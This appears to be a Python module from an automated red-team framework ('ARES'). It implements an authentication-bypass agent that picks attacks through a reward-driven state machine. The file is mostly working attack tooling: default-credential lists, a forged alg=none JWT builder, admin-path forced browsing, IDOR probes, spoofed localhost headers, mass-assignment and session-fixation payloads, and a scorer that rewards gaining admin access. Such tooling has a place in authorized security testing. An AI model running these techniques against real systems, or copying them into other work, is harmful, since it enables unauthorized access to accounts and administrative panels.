"""ARES - Authentication Bypass Specialist (Auth)
=============================================
This specialist finds ways past login pages and access controls.
It doesn't brute-force passwords — it finds LOGIC FLAWS that let
you bypass authentication entirely.

HOW AUTH BYPASS WORKS:
  Web apps protect admin pages with authentication checks. This
  specialist finds ways to skip those checks:

  1. Default credentials: admin:admin, root:password (still works on 30%+ of devices)
  2. JWT alg=none: Set the JWT algorithm to "none" to skip signature verification
  3. Forced browsing: Just go to /admin/ directly — maybe the check is only on /login
  4. Parameter pollution: Send role=user&role=admin — some frameworks take the last value
  5. Header bypass: X-Forwarded-For: 127.0.0.1 — pretend you're coming from localhost
  6. IDOR: Change user_id=1 to user_id=2 — access another user's data
  7. Mass assignment: Add role=admin to a registration form
  8. Token extraction: Find API keys in backup files, JS source, or error messages

STATE SPACE (4 dimensions, ~120 states):
  1. auth_type:    unk/basic/jwt/session/token (what auth mechanism?)
  2. has_session:  yes/no (did we get a session token?)
  3. login_found:  yes/no (did we find a login page?)
  4. last_response: auth/partial/blk/nul (did we get in? partially? blocked?)

ACTION SPACE (19 techniques):
  Credentials:  default_creds, credential_stuff
  JWT:          alg=none, RS256->HS256 confusion, KID injection
  Sessions:     fixation, cookie manipulation
  Access:       IDOR, forced browsing, parameter pollution, mass assignment
  Headers:      X-Forwarded-For, X-Original-URL, debug headers
  Advanced:     path bypass (/admin;/), verb tampering, token extraction
"""

from __future__ import annotations
import base64
import json

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)
from engine.exploit_taxonomy import get_all_payloads


class AuthSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'auth'
    SPECIALIST_NAME = 'Authentication Bypass'
    ATTACK_CLASS = 'auth_bypass'

    AVAILABLE_ACTIONS = [
        'default_creds', 'credential_stuff',
        'jwt_none_alg', 'jwt_key_confusion', 'jwt_kid_inject',
        'parameter_pollution', 'forced_browsing',
        'idor_probe', 'session_fixation',
        'cookie_manipulation', 'header_auth_bypass',
        'mass_assignment', 'registration_abuse',
        # Extended from taxonomy
        'path_auth_bypass', 'verb_tampering',
        'ip_whitelist_bypass', 'debug_header',
        'token_extraction', 'credential_chain',
    ]

    SEED_PAYLOADS = [
        'admin:admin', 'admin:password', 'root:root',
        'admin:123456', 'test:test', 'admin:',
    ]

    DEFAULT_CREDS = [
        ('admin', 'admin'), ('admin', 'password'), ('admin', '123456'),
        ('root', 'root'), ('root', 'toor'), ('admin', ''),
        ('user', 'user'), ('test', 'test'), ('guest', 'guest'),
        ('admin', 'admin123'), ('administrator', 'administrator'),
        ('admin', 'changeme'), ('admin', 'letmein'),
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'default_creds': 'admin:admin',
        'credential_stuff': '',
        'jwt_none_alg': '',  # Built dynamically
        'jwt_key_confusion': '',
        'parameter_pollution': 'role=admin&role=user',
        'forced_browsing': '/admin',
        'idor_probe': 'id=1',
        'session_fixation': 'PHPSESSID=controlled_session_id',
        'cookie_manipulation': 'admin=1; role=admin',
        'header_auth_bypass': 'X-Forwarded-For: 127.0.0.1',
        'mass_assignment': 'username=newadmin&password=pass&role=admin&is_admin=1',
        'registration_abuse': 'username=admin2&password=pass&admin=true',
    }

    ADMIN_PATHS = [
        '/admin', '/admin/', '/administrator', '/admin/dashboard',
        '/wp-admin', '/manage', '/panel', '/admin.php',
        '/dashboard', '/cpanel', '/admin/index.php',
        '/_admin', '/backend', '/admin/login',
    ]

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        auth_type = self.specialty_knowledge.get('auth_type', 'unk')
        has_session = 'yes' if self.specialty_knowledge.get('session_token') else 'no'
        login_found = 'yes' if self.specialty_knowledge.get('login_page') else 'no'
        resp = self._last_response_type()
        return f'a{auth_type}_s{has_session}_l{login_found}_r{resp}'

    def _last_response_type(self) -> str:
        if not self.attack_history:
            return 'unk'
        last = self.attack_history[-1]
        if last.fitness_score >= 0.9: return 'auth'
        if last.fitness_score >= 0.5: return 'partial'
        if last.fitness_score >= 0.2: return 'blk'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, 'admin:admin')

        if technique == 'default_creds':
            # Cycle through default creds
            idx = len(self.attack_history) % len(self.DEFAULT_CREDS)
            user, pwd = self.DEFAULT_CREDS[idx]
            base = f'{user}:{pwd}'

        elif technique == 'jwt_none_alg':
            # Build JWT with alg=none
            header = base64.urlsafe_b64encode(json.dumps(
                {"alg": "none", "typ": "JWT"}).encode()).decode().rstrip('=')
            payload_data = base64.urlsafe_b64encode(json.dumps(
                {"sub": "admin", "role": "admin", "iat": 1700000000}).encode()).decode().rstrip('=')
            base = f'{header}.{payload_data}.'

        elif technique == 'forced_browsing':
            idx = len(self.attack_history) % len(self.ADMIN_PATHS)
            base = self.ADMIN_PATHS[idx]

        elif technique == 'idor_probe':
            base = f'id={len(self.attack_history) % 20 + 1}'

        elif technique == 'header_auth_bypass':
            headers = [
                'X-Forwarded-For: 127.0.0.1',
                'X-Original-URL: /admin',
                'X-Rewrite-URL: /admin',
                'X-Custom-IP-Authorization: 127.0.0.1',
            ]
            base = headers[len(self.attack_history) % len(headers)]

        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        return Payload(
            type='auth', technique=technique, raw=base,
            target=ctx.target,
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        headers = response.get('headers', {})
        result = SpecialistResult()

        # Authenticated access indicators
        if any(w in body.lower() for w in ['dashboard', 'welcome admin', 'logged in',
                                             'admin panel', 'manage', 'settings']):
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # Session token obtained
        set_cookie = str(headers.get('set-cookie', ''))
        if set_cookie and any(w in set_cookie.lower() for w in ['session', 'token', 'auth', 'jwt']):
            result.fitness_score = 0.7
            result.reward = 5.0
            result.learned_facts['session_token'] = set_cookie[:100]
            return result

        # Redirect to admin (302 to dashboard)
        if status in (301, 302, 303) and 'location' in headers:
            loc = headers.get('location', '').lower()
            if any(w in loc for w in ['admin', 'dashboard', 'panel', 'home']):
                result.fitness_score = 0.8
                result.reward = 6.0
                result.success = True
                return result

        # Login page found
        if any(w in body.lower() for w in ['login', 'sign in', 'username', 'password']):
            result.fitness_score = 0.3
            result.reward = 0.5
            result.learned_facts['login_page'] = True
            if 'jwt' in body.lower() or 'bearer' in body.lower():
                result.learned_facts['auth_type'] = 'jwt'
            elif 'session' in body.lower() or 'cookie' in body.lower():
                result.learned_facts['auth_type'] = 'session'

        # 401/403 - auth required
        if status in (401, 403):
            result.fitness_score = 0.2
            result.reward = -0.5
            if 'www-authenticate' in headers:
                result.learned_facts['auth_type'] = 'basic'

        if result.fitness_score == 0:
            result.reward = -1.0

        return result
